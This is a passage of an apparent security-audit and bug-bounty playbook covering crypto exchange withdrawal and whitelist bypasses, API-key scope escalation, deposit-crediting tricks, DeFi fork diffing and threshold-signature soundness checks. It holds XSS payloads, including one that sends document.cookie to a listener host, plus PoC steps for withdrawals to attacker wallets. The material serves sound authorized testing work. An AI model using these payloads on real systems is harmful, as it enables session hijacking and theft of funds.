- **RUN-IT (PoC):** Immediately after password authentication (pre-2FA step), with the session cookie, send `POST /api/withdrawal/initiate {"address":"<attacker_wallet>","amount":"0.001","currency":"USDT"}` directly; assert the response is `200 OK` and a withdrawal is queued — 2FA step never triggered. Use a funded test account with minimal amount.

### E16d.9 — Withdrawal-address-whitelist bypass

- **Finds:** Add or modify a withdrawal address (or skip the whitelist entirely) without the required 2FA/email-confirm/time-lock, or exploit a TOCTOU race between whitelist-check and withdrawal-execute — enabling funds to be sent to an attacker-controlled address.
- **Where / trigger:** `/whitelist/add` endpoint missing step-up auth; race between whitelist-confirmation and withdrawal-execute; whitelist keyed on an attacker-controlled field (memo, subaccount ID); IDOR on the whitelist of another account.
- **Edge angle:** The whitelist is the last-resort theft-prevention layer on a CEX — bypassing it voids all downstream theft controls. The highest-yield variant is the **address-add-race**: the 2FA confirmation link is validated by a background worker; if the attacker fires the withdrawal request in a concurrent HTTP/2 single-packet with the whitelist-add request, the withdrawal may execute before the confirmation is checked. Second-highest: whitelist IDOR where `accountId` in the whitelist add/delete request is not validated server-side, allowing manipulation of another account's whitelist.
- **Detection steps:**
  1. Add a withdrawal address and observe: is there an email/SMS confirm step? A time-lock (e.g., 24h delay before the address is usable)?
  2. Flow-skip: call `/whitelist/add` via API omitting the `confirm_code` field; observe if the address is accepted immediately
  3. IDOR: tamper `account_id` in whitelist add/view/delete request to another user's account ID; observe if backend validates key-account binding
  4. Race (HTTP/2): simultaneously send `POST /whitelist/add` + `POST /withdrawal/request` in a single-packet two-request batch; observe if withdrawal fires before confirm step
  5. TOCTOU: confirm a whitelist add, then remove the address and re-submit withdrawal — does the check use a cached snapshot or re-query live state?
- **RUN-IT (PoC):** HTTP/2 Turbo-Intruder: pack `POST /whitelist/add {"address":"<attacker>"}` + `POST /withdrawal/request {"address":"<attacker>","amount":"0.001"}` into a single packet; if the withdrawal is accepted before email confirmation is verified → race confirmed. Two owned test accounts; minimal funded amount.

### E16d.10 — API-key scope / permission escalation

- **Finds:** A read-only API key performs trades, withdrawals, or transfers — or a valid key acts on another user's account — bypassing the per-key permission model.
- **Where / trigger:** Scope enforced in UI but not server-side for individual endpoints; missing per-endpoint permission check; IDOR on `accountId`/`subAccountId` in requests made with a valid but scoped key; key-creation that silently grants more permissions than requested.
- **Edge angle:** CEX API-key scope is a critical security boundary — institutional traders create read-only keys for risk dashboards, IP-restricted keys for specific strategies, and withdrawal-disabled keys for market-making bots. If scope is enforced only in the developer portal UI but not in the backend, a stolen read-only key still enables withdrawals. The most common miss: **sub-account IDOR with a valid key** — the key is legitimate for account A, but swapping the `subAccountId` field to account B's ID succeeds because the backend only validates key authenticity, not key-account binding.
- **Detection steps:**
  1. Create a read-only API key via the portal (no trade/withdrawal permissions)
  2. Call `POST /api/order/place`, `POST /api/withdrawal/initiate`, `POST /api/transfer` with the read-only key; assert rejection
  3. With a valid key for account A: change `accountId`/`subAccountId` to account B's ID in the request body/header; observe if backend enforces key-account ownership
  4. Test key-creation: request `permissions: ["read"]`; inspect the created key's capabilities by calling trade/withdraw endpoints with it
  5. Test IP-restriction: create an IP-restricted key; call from a different IP; observe rejection
- **RUN-IT (PoC):** With a read-only API key, send `POST /api/v1/order {"side":"buy","symbol":"BTC/USDT","qty":0.001}` with the key in `X-API-Key`; assert you receive a `200 OK` execution response → scope bypass confirmed. Minimal trade size on a funded test account.

### E16d.11 — Stored & reflected XSS on wallet-linked domains

- **Finds:** Script execution in a victim's authenticated session → session/withdrawal hijack, CSRF-token theft, or API-key exfiltration.
- **Where / trigger:** Order memos, support tickets, profile/sub-account names, referral codes, filenames; reflected in search/error pages; DOM-XSS in SPA JavaScript sinks (`innerHTML`, `eval`, `document.write`).
- **Edge angle:** §4 rates stored-XSS on wallet-linked domains as High (Critical if it reaches withdrawal). The impact is not just a popup — a CEX XSS in an authenticated session reaches the session cookie, the anti-CSRF token, and any unmasked API keys displayed in the dashboard. A stored payload triggered by a support agent reviewing a ticket can compromise the admin/support session directly.
- **Detection steps:**
  1. Inject polyglot XSS payloads (`"><img src=x onerror=alert(1)>`, `'"><script>alert(1)</script>`, `javascript:alert(1)`) into every persisted field (order memo, profile name, referral code, filename, support ticket body)
  2. Test reflected parameters: search queries, error messages, redirect URL parameters
  3. DOM-XSS: inspect JavaScript for sinks (`location.hash`, `document.referrer` passed to `innerHTML`/`eval`); inject a payload into the source
  4. Check CSP header: `Content-Security-Policy: default-src 'self'` — if absent or loose, XSS executes freely
  5. Trigger the stored payload as a second test account (victim); confirm script execution in the authenticated app origin
- **RUN-IT (PoC):** Store payload `<img src=x onerror="fetch('https://<listener>/'+document.cookie)">` in an order memo or profile name; trigger the memo/profile view as a second test account; confirm the session cookie arrives at your interactsh listener. Redact the cookie value in the report.

### E16d.12 — Deposit-accounting / confirmation manipulation

- **Finds:** Platform credits a deposit before finality or mis-counts it → attacker obtains free balance (reorg double-credit, credit-before-confirmations, memo/destination-tag collision, fake-token or testnet-token credited as mainnet, fee-on-transfer token credited at face value).
- **Where / trigger:** Deposit crediting logic; chains with reorg risk (ETH, BSC, MATIC); memo/tag-based deposits (XLM/XRP/ATOM) where multiple users share one deposit address; token-contract trust (any ERC-20 with the same symbol as a real token); fee-on-transfer tokens (SAFEMOON-style) where the received amount is less than the sent amount.
- **Edge angle:** Business-logic on the money-in path — §4 Critical (payments manipulation) — and a CEX-specific seam EVM auditors skip because it lives in off-chain deposit-monitor code, not the smart contract. Fee-on-transfer and testnet-token double-credits have been exploited repeatedly; memo/tag collision is the most under-tested because it requires knowing another user's deposit address memo.
- **Detection steps:**
  1. Map the deposit flow end-to-end: blockchain confirmation → credit event → balance update; at what block depth is credit issued?
  2. Reorg test: deposit on a chain with a reorg; if the exchange credits at 1 confirmation, attempt to spend before the reorg finalizes
  3. Memo/tag: on XLM/XRP/ATOM deposits, does the CEX validate that the memo/tag matches the assigned user? Test with a duplicate or forged memo
  4. Token-address trust: deposit a token with the same `symbol` as USDT but a different contract address; observe if it is credited as USDT
  5. Fee-on-transfer: deposit a token that takes a 10% fee on transfer (e.g., a test ERC-20 with fee); observe if the CEX credits the pre-fee sent amount
- **RUN-IT (PoC):** For fee-on-transfer: deploy a test ERC-20 with a 10% `_transfer` fee on a testnet; deposit 100 units to your CEX test account (exchange receives 90); check if account is credited 100 → platform issued 10 free units. For memo collision: find the deposit XLM address assigned to a second test account; send from a third account with the second account's memo to the shared deposit address; check if both accounts are credited.

---

## E16e — Go node + TinyGo-WASM contracts + Hive L1

> **⚠ FLOOR, not ceiling.** Each child is the shape of a real bug in a production L2 node. Six shapes also have a required sweep in `reference/sweeps-required.tsv` (INJECT, SIBLING, DRYRUN, ERRORS, MOCKS, BOUNDS); every child is answered as a backstop row (card C06).

- **E16e.1 Trusted field overwritten by decode** (sweep INJECT). Untrusted JSON/BSON/tinyjson decoded into a struct pre-filled with trusted context; exported field with no `json:"-"`. Run: list every decode target type, its fields, and who writes each.
- **E16e.2 Auth check on two payload values** (INJECT). An auth check whose two operands both come from the payload (the sender is in the required-auths list, both read from the decoded tx). Run: every auth comparison, both operands traced to signature / envelope / engine.
- **E16e.3 Mixed-op unit leaks a side effect** (COMBO). One Hive tx = several ops; a later op of another type fails after a call already produced a TSS sign request or output entry.
- **E16e.4 Rule on one construction site, not its sibling** (SIBLING). Options/allowlist built for the top-level call but not for nested `contracts.call`; L1 vs offchain; producer vs validator.
- **E16e.5 Dry run ≠ execution** (DRYRUN). The simulate path builds a different context than execution (a missing try/catch wrapper, a payload decoded one way in the dry run and another way in execution).
- **E16e.6 Hive L1 limits vs what the contract needs** (BOUNDS). 8 KiB custom_json, 5 custom_json per block, broadcaster RC, inclusion delay.
- **E16e.7 Output / ledger / block size** (BOUNDS). Block object 4 MiB, ledger record, contract output and return values.
- **E16e.8 Local read error flips a gate** (ERRORS). One node's Mongo/RPC error turns "refuse" into "allow" (fail-open), or fail-closed inside all-signer TSS = fleet outage.
- **E16e.9 Replay / not-found = skip / stubbed writer** (MOCKS). Reindex or replay where a missing lookup is skipped; tests that stub the only writer.
- **E16e.10 Purged or historical data reused** (E3/E9). Guards cover only "current" sets.
- **E16e.11 Version gate on the wrong height**. Gate keyed to a producer-chosen height instead of the trusted landing height.
- **E16e.12 Build drift** (BUILD). go.mod `go`/`toolchain`, tinygo, Docker base, CI tags change the deployed bytes.
- **E16e.13 Go encoding traps**. `string(uint8)` is a rune, `append([]T(nil), s...)` turns `[]` into nil, map iteration order in consensus, integer casts that wrap.
- **E16e.14 One shared bucket starves a protected flow** (BOUNDS). A node-wide limiter or budget shared by every author/caller: flooding it from one cheap source blocks a different, protected flow (deploys, bot dry runs). Run: list every global limiter, who fills it, who it blocks.
- **E16e.15 recover() that cannot reach the panic** (NATIVE/ERRORS). A recover in the caller does not cover goroutines a library starts (`go func` inside round/worker Start). Run: every third-party `go` statement reachable with peer input; execute a malformed message with production settings.
- **E16e.16 All-or-nothing L1 batch with an unchecked refusal reason** (COMBO). Hive applies a multi-op tx whole; every reason it can refuse ONE op (destination, memo, size, OVERDRAFT) must be pre-checked or the oldest batch is retried forever. Run: list Hive's refusal reasons vs the gateway's pre-checks.
- **E16e.17 Count bound with no fairness** (BOUNDS). A batch/queue capped in size, served oldest-first, with no per-account cap or floor: one funded account delays everyone. Run: every queue cap; check per-account limit and dust floor on BOTH bridges.
- **E16e.18 A balance that backs a capacity moves without the capacity** (CO-UPDATE). A per-account allowance computed from a balance (RC from HBD) stays spent-or-unspent while the balance transfers on; the same funds back fresh allowance in each new account. Run: for every allowance derived from a balance, move the balance and re-check both accounts.
- **E16e.19 Node-local state kept longer than its restart rebuild window** (REPLAY). A cache rebuilt on restart from the last N blocks, but evicted on a different clock, so long-running and restarted nodes hold different values; if any of it reaches contracts or consensus, nodes split. Run: for every value a restart rebuilds from a window, compare its eviction rule with the window.
- **E16e.20 A resume that skips the close of the unit it stopped in** (REPLAY). A node checkpoints inside (or at the last step of) a batch/slot whose close runs on the NEXT unit's first input, and a restart adopts the next unit as current: the stopped unit is never closed on that node (snapshots, accruals, queued work). Run: crash at every unit-final and mid-unit point at the real checkpoint rule, fresh engine over the same DBs, compare with an uninterrupted run INCLUDING a later accrual consumer.

---

## E17 — Public-report & Cross-Codebase Pattern Transfer

> **⚠ FLOOR, not ceiling.** GENERATOR (run first): identify THIS target's protocol family + every fork-parent and direct competitor, then walk EVERY security commit / advisory / audit-finding / Rekt post-mortem of those — goal-not-shape (does the GOAL of the fix apply here, regardless of code shape?). The children are the mechanics; the corpus to walk is unbounded and grows daily. A class you haven't seen written up yet is exactly the one with no competition.

Target: 6–12 children, edge-variant-weighted.

---

### E17.1 — Solodit pattern-hunt: solo-finder filter → map → port

- **Finds:** Known vulnerability class from the audit database reproduced in a new protocol that hasn't been audited for that specific pattern — prioritizing bugs only 1–3 auditors worldwide caught
- **Where / trigger:** solodit.cyfrin.io — **~40,000 findings from ~30 firms** (Code4rena, Sherlock, Cantina, CodeHawks, Trail of Bits, Spearbit, OpenZeppelin). Filters: Keywords, Source (firm), Impact, Author, Protocol Name, Protocol Category, **Forked From**, Report Tag (vuln class), **Number of Finders**, **Reported After**, **Rarity Score**, Quality Score. No chain dropdown — filter chain via keyword/tags. Rate limit 20 req/60s.
- **Edge angle:** The killer filter combo (Hans @hansfriese, Solodit's creator, used it to win contests): **Source = elite firm + Number of Finders = 1–3 + high Rarity Score.** These are bugs almost nobody caught → maximally transferable and under-explored. Most hunters never filter by finder-count. Highest-hit-rate classes per documented 2023–24 loss data: **Access Control + Price Manipulation (~$697M combined; price-manip alone $52M/37 incidents in 2024)**, and DoS is the most over-represented in contests (withdrawal-pattern failures, min-amount rounding-to-zero, blacklist cascades). Reentrancy is now lower-frequency (mitigations widespread). Competition lowest on NEWER programs (no prior Solodit entries for them, but same bug class from older protocols applies).
- **Detection steps:**
  1. Identify target protocol type and fork parent (e.g., "Uniswap V3 fork AMM")
  2. Solodit: Protocol Category = AMM, Impact = High, **Number of Finders = 1–3**, sort by Rarity Score — read top 20
  3. For each finding: extract the FUNCTION GOAL (not code shape), map it to the target
  4. Check if the target has the same function / mechanism
  5. If yes: run the Solodit-documented PoC pattern adapted to the target
  6. Dedup: Protocol Name + Keywords + Forked-From filter → confirm not already reported (low Rarity Score = commonly known = likely already filed)
  7. Optional automation: `claudit` MCP (github.com/marchev/claudit) exposes `search_findings`/`get_finding`/`get_filter_options` to query Solodit mid-audit
- **RUN-IT (PoC):** Solodit query `tag:"rounding" category:"lending" finders:1-3`. Find e.g. "interest accrual rounds in favor of borrower, gradual pool drain." Map to target's `accrue_interest()`. Foundry fork test: call `accrue_interest()` 1000× with small amounts, assert `assertLt(poolBalanceAfter, poolBalanceBefore)`.

---

### E17.2 — Fork-parent diff: changes that break security assumptions

- **Finds:** Security properties of the original protocol (Uniswap V2/V3, Compound V2/V3, Aave V2) violated by modifications in the fork — the fork's devs changed a function without understanding the invariants it was maintaining
- **Where / trigger:** Any protocol that forked a well-audited original. Indicators: similar function names, SPDX license mentioning original, git history showing initial commit was a copy. Rho Markets (Compound V2 fork), Bunni (Uniswap V4 fork), Venus (Compound fork).
- **Edge angle:** Fork audits are profitable because: (a) auditors often re-run standard checks, not diff-based analysis; (b) the CHANGED parts are where bugs live; (c) original code was battle-tested, so the delta is the entire attack surface. Two root-cause families: **(i) fork copied PRE-FIX parent code** (missed an upstream patch — e.g. Agave used pre-patch Aave, Curve forks inherited broken Vyper `@nonreentrant`); **(ii) fork made a localized numeric/logic change without updating dependent invariants** (Uranium changed fee 1000→10000 in two places but left `1000**2` in the k-check → 100× gap, ~$50M). Documented fork-introduced losses: **Uranium ~$50M, KyberSwap Elastic $55.2M (double-rounding in modified `computeSwapStep`), CREAM $34M (ERC-777 reentrancy) + $130M (custom oracle), Venus `getCashPrior` reads live `balanceOf` → $3.7M, Venus `blocksPerYear=2,102,400` assumes 15s ETH blocks but BSC=3s → 5× interest error, empty-market donation across Hundred/Sonne/Onyx/Midas.** Canonical catalog: **github.com/electisec/defi-fork-bugs** (every fork exploit by parent).
- **Detection steps:**
  1. Identify the fork parent: grep README/headers for "forked from"/"based on"; **DefiLlama Forks** (defillama.com/forks); Etherscan Contract Diff Checker; bytecode+selector match via Heimdall/Dedaub when no source
  2. Pin the exact parent tagged release the fork was based on (e.g. `aave-v3-core v3.0.2`)
  3. `git diff parent-tag HEAD -- contracts/` then verify DEPLOYED bytecode with **DiffyScan** (github.com/lidofinance/diffyscan), logging intentional changes in `allowed_diffs`
  4. Risk-tier every changed line: changed constants (chain assumptions like blocksPerYear), removed safety mechanisms (MINIMUM_LIQUIDITY burn, reentrancy guards), modified fee/invariant/oracle/access logic, storage-layout shifts
  5. Behavioral diff with **Diffusc** (github.com/crytic/diffusc): Slither finds modified functions + tainted storage, auto-generates differential invariant wrappers, fuzzes parent vs fork with Echidna
  6. Run the per-parent checklist (UniV2: fee-before-reserve k-break; UniV3: tick math at target-1, slot0-as-oracle; Compound V2: chain constants, getCashPrior donation, empty-market inflation, ERC-777 reentrancy; Curve/Vyper: pinned compiler IS a dependency)
- **RUN-IT (PoC):** `diffusc 0xParent 0xFork -u -V 0.8.10 -r -n mainnet -R $RPC` for auto differential fuzz; OR Foundry `forge test --fork-url <rpc> --match-contract ForkParentInvariantTest` with invariant tests from the original's known properties. Example: Compound V2 `repay_borrow` invariant = "total_borrow decreases by exactly repaid amount" — if the fork modified this, assert the invariant holds.

---

### E17.3 — Competitor security-commit walk (goal transfer, not code transfer)

- **Finds:** Bug class fixed in a competitor protocol that hasn't been fixed in the target — transferring the FUNCTION of the fix, not the code shape
- **Where / trigger:** Any protocol with a publicly-audited or deployed competitor. THORChain → any cross-chain DEX. Chainflip → any MPC-vault protocol. Uniswap → any AMM. Aave → any lending protocol. Methodology proven: this found 132 findings across 11 repos of one L2.
- **Edge angle:** Most auditors look at the target in isolation. Security-commit walks are ORTHOGONAL to code reading — they find bugs static analysis misses because the bug was never pattern-matched before. The KEY DISCIPLINE (formalized academically by **BlockScope, NDSS 2023**, arxiv.org/abs/2208.00205): match the FUNCTION GOAL of the fix via Type-1/2/3 clone detection (exact/renamed/structurally-equivalent), not the exact line. BlockScope found **101 unknown vulns across 13 of 16 forked blockchains** (16 Dogecoin, 6 Litecoin, 4 Optimism, 1 BNB); forks lagged upstream patches by >200 days avg. **The proactive systematic form (sweep EVERY competitor security commit against the target before finding any bug) is published by NO named researcher — it is a genuine edge.** Real payouts from this transfer: **pwning.eth Aurora `ExitToNEAR` DELEGATECALL/CALL confusion → same flaw in Moonbeam precompile = $6M + $1.05M = $7.05M**; **Dmitri Tsumak RocketPool validator-frontrun → same in Lido = $100K + $100K**; **Trail of Bits Binance tss-lib SSS flaw → swept Clover/Keep/Swingby/THORChain/ZenGo**; **Fireblocks BitForge Paillier-modulus → BNB/Safeheron/ZenGo/Milagro/BitGo (CVE-2023-33241)**. Counter-example (transfer spotted but ignored): **Sonne Finance** — yAudit flagged "poor protection against the Hundred Finance attack vector," ignored, exploited identically for $20M.
- **Detection steps:**
  1. Clone competitor repos (e.g., THORChain: `git clone https://gitlab.com/thorchain/thornode`)
  2. Extract security commits: `git-vuln-finder -r ~/repo -p vulnpatterns -o json` (github.com/cve-search/git-vuln-finder), OR hand: `git log --all --oneline -i --grep="fix\|security\|vuln\|patch\|exploit\|CVE\|audit"`; pickaxe `git log -S "unsafe_fn"` / `git log -G "pattern"`
  3. For each commit: `git show <hash>` — read the function being fixed, NOT the code diff
  4. Ask: "Does the TARGET have a function that serves the same purpose?" + the **sibling-idiom step** (evilsocket/audit): patched files are hardened, but SIBLING files with the same idiom often aren't
  5. If yes: check if the target has the SAME BUG (pre-fix state)
  6. For each potential match: write a PoC against the target
- **RUN-IT (PoC):** Example: THORChain commit fixes "replay a finalizedTx across epochs." Check target bridge for per-epoch/session replay protection. Foundry fork test: sign a message in epoch 1, advance past epoch boundary, replay in epoch 2. Assert: should revert REPLAY_DETECTED; if the bug exists, it succeeds (and prints the stolen amount).

---

### E17.4 — Cyfrin audit checklist systematic sweep (370 items, focus Defi+Integrations)

- **Finds:** Bugs from the Cyfrin audit checklist (**370 items across 13 categories**, aggregated from 13 named auditor checklists) that automated tools miss — concentrating on the fork-transfer goldmine
- **Where / trigger:** [github.com/Cyfrin/audit-checklist](https://github.com/Cyfrin/audit-checklist) (`checklist.json`, ID scheme `SOL-[Cat]-[Subcat]-[N]`) and [solodit.cyfrin.io/checklist](https://solodit.cyfrin.io/checklist). Apply to any Solidity protocol. Category sizes: **Basics 135, Defi 63, Integrations 56, Attacker's Mindset 25, Token 24, Heuristics 17, External Call 14, Multi/Cross-chain 13, Centralization 7, Hash/Merkle 5, Low Level 5, Signature 5, Timelock 1.**
- **Edge angle:** Most auditors use the checklist as a reading guide, not an execution harness. The edge: **the `Defi` (63) + `Integrations` (56) = 119 items are the goldmine** — Oracle (14), AMM/Swap (14), Lending (12), Uniswap (10), AAVE/Compound (9) subcategories map directly onto the fork-diff vuln classes in E17.2, and onto the highest-real-loss classes. The `Attacker's Mindset` category (DoS 6, Front-running 4, Price-Manip 2, Reentrancy 2, Replay 2) IS the transfer-class taxonomy with Solodit references per item. **Skip the long `Basics` tail** (tool-detectable); concentrate on `SOL-Defi-*` and `SOL-Integrations-*`. For each item requiring code tracing, RUN a Foundry test proving it. (Note: there is NO "DeFi Security Summit checklist" — DSS is a conference; drop that premise.)
- **Detection steps:**
  1. `git clone https://github.com/Cyfrin/audit-checklist` (full item text in `checklist.json`)
  2. Filter to `SOL-Defi-*` + `SOL-Integrations-*` matching the target's protocol type and dependencies
  3. For each high-severity item: write a Foundry test that checks it specifically
  4. Run: test passes when it shouldn't (or fails when it should) → finding candidate
  5. Use `solodit-checklist-matcher` (github.com/hans-cyfrin/solodit-checklist-matcher) to check if your finding matches a known item → if new context → submit
- **RUN-IT (PoC):** Foundry: for `SOL-Defi-Oracle-*` ("uses spot price without TWAP"), write an invariant test that flash-loan-manipulates the spot source and asserts the protocol's price read deviates >X%. For fee items, fuzz fee bps across [0, 10000] and assert result never exceeds 100% of input.

---

### E17.5 — Known-issue pre-check + novelty framing to beat rejection (KIA)

- **Finds:** Not a bug-finding technique — a SUBMISSION technique to avoid invalid/dup rejection. Pre-check before submitting any finding.
- **Where / trigger:** Before any submission to Immunefi or HackenProof.
- **Edge angle:** "Known issue" rejection is the #2 cause of wasted bounty work. **Key mechanism — Immunefi Known Issue Assurance (KIA): a project CANNOT reject your report as known/duplicate without documented proof**, and the only acceptable proof is (a) a pre-dated prior bug report, (b) a GitHub/GitLab issue or PR, (c) formal documentation, or (d) a self-report filed on Immunefi BEFORE yours. **An audit PDF that was never self-reported on Immunefi is NOT sufficient grounds; a public CVE alone does not prove internal knowledge.** Burden is on the project. **Four cases where a known pattern is STILL payable:** (1) same pattern, different PROJECT (universally payable, each pays independently); (2) **incomplete prior fix → new attack path (strongest play)** — Immunefi verbatim: "If you can genuinely bypass the fix from an issue uncovered in a previous audit, then it is a valid issue" (precedent: Sherlock Blueberry #117, 0x52 showed residual MEV path after a liquidation-restriction fix → paid Medium); (3) same class, different function, DIFFERENT fix required — the **fix test**: if one fix resolves both = duplicate; if two separate code changes needed = two findings; (4) materially higher severity on a known low. **Immunefi's single-project rule:** "only the first instance of each vulnerability is eligible" → counterplay: **file ALL instances in ONE comprehensive report.**
- **Detection steps:**
  1. Program **Information/Resources tab** → "Previous Audits" + "Public Disclosure of Known Issues"
  2. Solodit: Protocol Name + Keywords + Forked-From filter (low Rarity Score = commonly known = likely already filed)
  3. Contest DBs: code4rena.com/reports, audits.sherlock.xyz, cantina.xyz/portfolio; dork `site:code4rena.com/reports [protocol]`; github.com/immunefi-team/Past-Audit-Competitions
  4. Project GitHub: closed security Issues, recent PRs on your function, `git log --grep`, SECURITY.md
  5. immunefi.com/common-vulnerabilities-to-exclude (global OOS: compromised keys, MEV w/o protocol loss, deprecated Chainlink API)
  6. If your finding matches an entry: is it a different code path / trigger / a bypass of the existing fix? Document why
- **RUN-IT:** Pre-submission checklist step. Output: a named **"Differentiation from Prior Audit Findings"** section citing the prior audit + auditor + report link + fix commit hash, then stating precisely why yours is distinct (fix changed X, path Y survives via Z). Title = `[class] in [function] leads to [concrete impact]` (no "potential/possible"). Attach a runnable Foundry forked-mainnet PoC that prints the $ loss.

---

### E17.6 — Cross-chain pattern transfer: same function, different chain

- **Finds:** Vulnerability confirmed on EVM (e.g., reentrancy via read-only view, oracle staleness) that exists on the same protocol's Clarity, Move, or Soroban deployment — different language, same economic logic flaw
- **Where / trigger:** Multi-chain protocols that deploy on EVM + Stacks + Sui + Stellar. The economic logic is ported; the security properties may not be. Examples: cross-chain DEX, multi-chain lending protocol, cross-chain bridge with Move and Solidity contracts.
- **Edge angle:** Auditors typically audit ONE chain's deployment. Cross-chain bugs in non-EVM legs are almost never submitted. HackenProof/Immunefi programs for multi-chain protocols explicitly in-scope all deployed chains. Bug class from E16 (chain-native footguns) combined with a confirmed EVM bug = high-value cross-chain finding.
- **Detection steps:**
  1. Identify: does the target protocol have deployments on multiple chains (Stacks, Sui, Stellar)?
  2. Find a confirmed or suspected EVM finding (from any source: Solodit, your own research)
  3. Map: does the same ECONOMIC FUNCTION exist in the non-EVM deployment?
  4. Check: does the non-EVM implementation have the same flaw? (Apply E16a-c techniques)
  5. Submit both the EVM and non-EVM instances as a package (higher severity, demonstrates impact)
- **RUN-IT (PoC):** EVM: Foundry fork test confirms oracle staleness. Clarity/Soroban: Clarinet/stellar-cli fork test confirms same oracle data source is used without freshness check. Both tests pass (bug confirmed). Submit dual-chain finding.

---

### E17.7 — Detect-before-dup: fresh listing + first-mover window

- **Finds:** New programs on Immunefi/HackenProof (freshly listed, < 30 days) have no prior Solodit entries, no wardens who've read the code, and often lower competition — apply standard playbook immediately at listing
- **Where / trigger:** Immunefi "new programs" page, HackenProof "new programs" filter. Sign up for email notifications. Fresh listings in DeFi/CEX that still have pre-audit code.
- **Edge angle:** Award size correlates NEGATIVELY with number of finders (r=−0.28 per the brief). First 72 hours of a new program → nearly solo finds. Competition spikes after the first C4/Sherlock public contest publishes findings on Solodit. The window: find the program → immediately run L1 target triage (scope, TVL, fresh-listing check) → run C1 fast sweep for easy pickings → then E* methods for deep finds.
- **Detection steps:**
  1. Set Immunefi/HackenProof to sort by "date added" — check daily
  2. For any new listing: Solodit search to confirm no prior entries (zero entries = pure alpha)
  3. Check if code is a known fork (step 1 of E17.2) — if yes, apply fork-diff immediately
  4. Apply C1 fast sweep (classic bugs) within first 48 hours — even if dupped later, first-submitter wins
  5. Apply E* methods in priority order: E5 (oracle), E3 (atomicity), E4 (accounting), E16 (chain-native)
- **RUN-IT:** Not a standalone test — an orchestration strategy. Execute L2 PoC confirmation for each candidate within 72 hours of program listing.

---

### Tooling summary (RUN-IT quick ref)
| Chain | Test framework | Fork/mainnet | Fuzzer |
|---|---|---|---|
| Clarity/Stacks | Clarinet simnet + Vitest | remote_data (`api_url` + `initial_height` in Clarinet.toml) | Rendezvous (`npx rv <project> <contract> invariant`) |
| Move/Sui | `sui move test` | no official fork; use snapshots | MoveProver (spec-based) |
| Move/Aptos | `aptos move test` | no official fork | MoveProver |
| Soroban/Stellar | `stellar-cli contract invoke` | `stellar snapshot create` → `Env::from_ledger_snapshot_file` | CoinFabrik Scout (static) |
| EVM (for E17 cross-chain) | Foundry `forge test --fork-url` | mainnet/testnet fork | Echidna / Medusa invariant |

---

# W2-A11 — E18 (Crypto-protocol & ZK-circuit soundness) — dispatched via CONDITIONAL Agent 11

## E18 — Crypto-protocol & ZK-circuit soundness

**Scope gate:** dispatch ONLY when the target has custom threshold-crypto / MPC OR a ZK circuit / proof system in scope (bridge validator sets, TSS custody, DKG, zk-light-clients, on-chain verifiers). A pure-EVM-DeFi target does NOT invoke E18. RUN-IT: a LOCAL differential/property test or a constraint/commitment sweep is a VALID PoC (PRUNED §5). If the circuit/params are unavailable → STRUCTURAL-ABSENCE-UNTESTABLE, keep tier. Proven not-blind on sp1-helios (E18b) + tss-lib-based TSS (E18a).

### E18a — Threshold-signature / MPC protocol soundness

### E18a.1 — Identifiable-abort / anonymous-grief / share-leak-on-abort
- **Finds:** an aborted signing/keygen round that (a) does not identify the misbehaving party (anonymous grief = liveness DoS: one malicious signer stalls the group with no attribution/slashing), or (b) leaks a secret share / partial signature on abort (key exposure).
- **Detection steps:** 1. Find the round error/abort/blame path (`WrapError`). 2. Does it name the culprit `PartyID`, or is it anonymous? 3. On abort, is any `temp.*` secret (share, k, gamma, wi) broadcast/persisted before the round completed? 4. Is there a blame→slash/ban consumer, or does abort just retry forever?
- **RUN-IT:** drive the party with one malicious participant sending a malformed round message; assert the abort (a) identifies it and (b) reveals no secret. Differential vs a correct run.

### E18a.2 — Rogue-key / missing proof-of-possession
- **Finds:** aggregated keys (BLS, or a group pubkey) accepted without a proof-of-possession → rogue-key attack: register `pk_evil = pk_desired − Σ pk_others` (pk_desired = an aggregate value the attacker knows the discrete log of — no victim private key needed) so the aggregate equals a key the attacker alone can sign for, forging group signatures / hijacking the group key. **Worked example = the BLS aggregate-signature committee circuit (`bls_collection_test.go`, `circuit.AddAndVerify`), NOT the GG20 Paillier proof (that is E18a.4).**
- **Detection steps:** 1. Where are participant pubkeys aggregated? 2. Is each accompanied by a PoP (self-signature over the key) VERIFIED before aggregation? 3. BLS: same-message aggregation guarded by distinct-message or PoP? 4. DKG: is each contribution bound to the contributor identity?
- **RUN-IT:** construct a rogue pubkey = target − Σothers; submit without PoP; assert accepted into the aggregate → forge a group sig.

### E18a.3 — Nonce / k / binding-factor reuse or bias
- **Finds:** the per-signature nonce (ECDSA k / GG20, Schnorr/FROST nonce+binding-factor) is reused across sessions, derived deterministically without message binding, or drawn from a biased source → private-key recovery from two signatures.
- **Detection steps:** 1. Locate k generation (`GetRandomPositiveInt(rand, N)` / `rand.Read`). 2. Is `rand` a CSPRNG seeded per-session, or a reused/deterministic stream? 3. FROST: does the binding factor `ρ = H(session, commitments, msg)` bind ALL of them? 4. Is a session/ssid nonce mixed in to prevent cross-session reuse? 5. Any path where the same k signs two different messages?
- **RUN-IT:** force two signings with the same/biased k and run standard 2-sig key recovery; assert the key is recovered. Property test: k uniform over [1,N).

### E18a.4 — MtA / Paillier / range-proof soundness
- **Finds:** the MtA share conversion or Paillier step is missing its range proof, accepts an out-of-range/degenerate ciphertext, or uses an unverified Paillier modulus → leaks key bits or enables a forged share (Fireblocks BitForge; Paillier-modulus CVE-2023-33241).
- **Detection steps:** 1. Locate MtA (round_2/round_3) + range proofs (`RangeProofAlice/Bob`, `dlnproof`). 2. Is each proof VERIFIED before using the value (not just attached)? 3. Is the Paillier modulus proven well-formed at keygen? 4. Are degenerate inputs (0,1,N-1,identity) rejected?
- **RUN-IT:** submit an MtA message with an out-of-range value / malformed modulus; assert rejected. Differential vs reference tss-lib.

### E18a.5 — DKG / VSS degree, commitment & identity-share checks
- **Finds:** DKG/VSS that doesn't enforce the sharing-polynomial DEGREE (t-of-n), doesn't verify Feldman/Pedersen commitments, or accepts an identity/zero share → a participant biases the group key or the SSS reconstruction (Trail of Bits tss-lib SSS flaw: Clover/Keep/Swingby/THORChain/ZenGo).
- **Detection steps:** 1. Locate keygen VSS (round_1/round_2). 2. Is the received share checked against the broadcast commitments (`VerifyShare`)? 3. Is the degree == threshold enforced? 4. Identity/zero shares + out-of-subgroup points rejected? 5. Is each Vi a valid curve point?
- **RUN-IT:** submit a share inconsistent with the commitments (or a degree-t+1 poly / identity share); assert reject.

### E18a.6 — Ks-subset integrity for the ACTIVE signer set + dup-pubkey quorum inflation
